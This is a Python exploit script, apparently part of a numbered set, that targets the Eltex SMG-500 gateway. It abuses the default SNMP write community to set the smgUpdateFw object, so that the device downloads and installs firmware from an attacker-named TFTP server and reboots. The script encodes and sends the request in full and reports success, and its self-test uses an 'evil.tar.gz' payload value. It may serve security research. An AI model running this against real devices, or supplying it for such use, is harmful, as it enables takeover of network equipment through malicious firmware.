#!/usr/bin/env python3
"""B09-29 / Eltex SMG-500: SNMPv2c SET on ELTEX-SMG::smgUpdateFw with the default write community.

Vendor behaviour (fs/snmpd, ELTEX-TMG/tmg.c): a SET whose value is "<file> <tftp-server-ip>" runs
    tftp -g -r <file> -l /tmp/firmware/fw_copy_XXXXXX <tftp-server-ip>
    cp  -> /tmp/firmware/firmware.tar.gz ; /usr/local/scripts/test_firmware ; reboot -f
so the device installs whatever that TFTP server hands out (the package only has to carry a matching image.hash).

Use this against a device you own or a lab VM only.
usage: snmp_set_updatefw.py <device-ip> '<file> <tftp-server-ip>' [community=private]
       snmp_set_updatefw.py --selftest          (encode the request and decode it again on a loopback socket)
"""
import socket, struct, sys

OID_SMG_UPDATE_FW = (1, 3, 6, 1, 4, 1, 35265, 1, 29, 25)   # enterprises.eltexLtd.elHardware.smg.smgUpdateFw


def tlv(tag, payload):
    n = len(payload)
    if n < 0x80:
        return bytes((tag, n)) + payload
    ln = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes((tag, 0x80 | len(ln))) + ln + payload


def integer(v):
    b = v.to_bytes((v.bit_length() + 8) // 8 or 1, "big", signed=True)
    return tlv(0x02, b)


def oid(arc):
    first = bytes((40 * arc[0] + arc[1],))
    out = bytearray(first)
    for x in arc[2:]:
        chunk = [x & 0x7f]
        x >>= 7
        while x:
            chunk.append(0x80 | (x & 0x7f))
            x >>= 7
        out += bytes(reversed(chunk))
    return tlv(0x06, bytes(out))


def build_set(community, value, req_id=1):
    vb = tlv(0x30, oid(OID_SMG_UPDATE_FW) + tlv(0x04, value.encode()))
    pdu = tlv(0xA3, integer(req_id) + integer(0) + integer(0) + tlv(0x30, vb))
    return tlv(0x30, integer(0) + tlv(0x04, community.encode()) + pdu)   # version = 0 (SNMPv1/v2c message)


def read_tlv(buf, pos):
    tag, n = buf[pos], buf[pos + 1]
    pos += 2
    if n & 0x80:
        k = n & 0x7f
        n = int.from_bytes(buf[pos:pos + k], "big")
        pos += k
    return tag, buf[pos:pos + n], pos + n


def describe(msg):
    """minimal decoder: enough to print community, PDU type, error-status and the first varbind"""
    _, msg_body, _ = read_tlv(msg, 0)
    tag, ver, p = read_tlv(msg_body, 0)
    tag, comm, p = read_tlv(msg_body, p)
    tag, pdu, p = read_tlv(msg_body, p)
    _, rid, q = read_tlv(pdu, 0)
    _, err, q = read_tlv(pdu, q)
    _, idx, q = read_tlv(pdu, q)
    _, vbs, q = read_tlv(pdu, q)
    _, vb, _ = read_tlv(vbs, 0)
    _, o, r = read_tlv(vb, 0)
    arcs, x = [o[0] // 40, o[0] % 40], 1
    while x < len(o):
        v = 0
        while True:
            v = (v << 7) | (o[x] & 0x7f)
            x += 1
            if not o[x - 1] & 0x80:
                break
        arcs.append(v)
    vtag, val, _ = read_tlv(vb, r)
    return dict(version=tag and int.from_bytes(ver, "big"), community=comm.decode(), pdu_type=hex(tag),
                error_status=int.from_bytes(err, "big", signed=True), error_index=int.from_bytes(idx, "big", signed=True),
                oid=".".join(map(str, arcs)), value_tag=hex(vtag), value=val.decode("latin1"))


def selftest():
    srv = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    srv.bind(("127.0.0.1", 0))
    srv.settimeout(5)
    req = build_set("private", "evil.tar.gz 192.0.2.10", req_id=42)
    cli = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    cli.sendto(req, srv.getsockname())
    data, addr = srv.recvfrom(1500)
    print(f"selftest: sent {len(req)} bytes to a loopback decoder; decoded fields:")
    for k, v in describe(data).items():
        print(f"  {k:13s} {v}")
    srv.close(); cli.close()


if __name__ == "__main__":
    if sys.argv[1:] == ["--selftest"]:
        selftest()
        sys.exit(0)
    if len(sys.argv) not in (3, 4):
        sys.exit(__doc__)
    host, value = sys.argv[1], sys.argv[2]
    community = sys.argv[3] if len(sys.argv) == 4 else "private"
    pkt = build_set(community, value)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(5)
    s.sendto(pkt, (host, 161))
    try:
        resp, _ = s.recvfrom(1500)
    except socket.timeout:
        sys.exit(f"no SNMP response from {host}:161 (agent not reachable, or community/ACL rejected silently)")
    d = describe(resp)
    print(f"response from {host}: {len(resp)} bytes")
    for k, v in d.items():
        print(f"  {k:13s} {v}")
    if d["pdu_type"] == "0xa2" and d["error_status"] == 0:
        print("SET accepted: the device fetches the file over TFTP, runs test_firmware and reboots")
    else:
        print("SET not accepted (see error_status: 2 = noSuchName, 5 = readOnly/wrongCommunity, 6 = noAccess)")
